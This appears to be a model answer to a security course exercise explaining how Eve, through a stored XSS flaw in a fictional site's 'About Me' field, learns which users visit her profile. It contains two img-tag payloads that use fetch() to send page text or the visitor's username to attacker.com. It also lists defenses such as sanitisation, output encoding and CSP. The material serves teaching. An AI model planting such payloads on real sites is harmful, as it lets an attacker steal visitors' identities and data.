# Question A: Privacy Violation — How Eve Can Discover Profile Visitors' Usernames

## Attack Overview

This is a **Stored Cross-Site Scripting (XSS)** attack leading to a **privacy violation**.

---

## Step-by-Step Attack Description

### 1. Prerequisite: Stored XSS Vulnerability

Eve is able to inject arbitrary HTML content into the *About Me* section of her profile page, and this content is **server-side stored** and then **rendered for every user** who visits Eve's profile. Since the platform does not properly sanitize or escape this user-controlled input, it constitutes a **Stored XSS vulnerability**.

### 2. Exploiting the Displayed Username

The problem statement specifies that *when a user logs in, their username is displayed for them at the corner of the page*. This means that for any logged-in user, the username exists as readable text in the HTML DOM of the profile page (or at least on any page within the site).

### 3. The Payload

Eve crafts an HTML `<script>` tag (or an `<img>` tag with an `onerror`/`onload` handler, or any other event-triggered attribute) as the content of her *About Me* section. When Alice (or any other user) visits Eve's profile, the browser parses and executes this script in the context of `friendly.com`.

A concrete payload Eve might store is:

```html
<img src="https://attacker.com/steal?u=" onload="fetch('https://attacker.com/steal?u=' + encodeURIComponent(document.body.innerText))" />
```

Or more precisely, targeting the specific DOM element where the username is displayed:

```html
<img src="x" onerror="fetch('https://attacker.com/log?user=' + encodeURIComponent(document.querySelector('#username').innerText))" />
```

### 4. Exfiltration

The script executes in the **victim's browser** in the security context of `friendly.com`. This means:

- **The Same-Origin Policy does not prevent** the script from reading the page's DOM and sending data to any external server (the victim's browser makes an outgoing request to Eve's server).
- The script can access **any cookies** associated with `friendly.com` (including session/authentication cookies), since they are set for that domain.
- The script can **read the username** from wherever it appears in the DOM — for example, by targeting the specific DOM element where the username is rendered at the corner of the page.

The exfiltrated data (the victim's username) is sent to a server that Eve controls (e.g., `attacker.com`), which logs the username along with a timestamp.

### 5. Result

Every user who views Eve's profile while logged in triggers this script, causing their username to be silently sent to Eve's server. Eve can thus build a **list of all usernames** of users who have visited her profile — achieving exactly the privacy violation the platform claims to prevent.

---

## Why This Works: Security Properties Violated

| Property | Explanation |
|---|---|
| **Same-Origin Policy (SOP)** | SOP only restricts *cross-origin* reads. The injected script runs as **same-origin** code (it is served from `friendly.com` as part of the profile page), so it has full access to the DOM and cookies of `friendly.com`. |
| **Output Encoding / Input Sanitization** | The platform fails to sanitize user-controlled HTML in the *About Me* field, allowing arbitrary script execution. |
| **Content Security Policy (CSP)** | Unless a strict CSP is in place (e.g., `script-src 'self'` with no inline scripts allowed), inline scripts execute without restriction. |

---

## Defense

To prevent this attack, the platform should:

1. **Sanitize HTML output** using a whitelist-based approach (e.g., OWASP Java HTML Sanitizer or DOMPurify) rather than allowing arbitrary HTML.
2. **Encode output** according to the context (HTML entity-encode special characters like `<`, `>`, `&`, `"`, `'`) before rendering user content.
3. **Deploy a strict Content Security Policy** (CSP) header to prevent inline script execution:
   ```
   Content-Security-Policy: script-src 'self';
   ```

---

**Conclusion:** Eve exploits Stored XSS to inject a script that reads the visiting user's username from the DOM and exfiltrates it to Eve's own server, thereby discovering the identities of all users who visit her profile — directly subverting the platform's privacy guarantee.
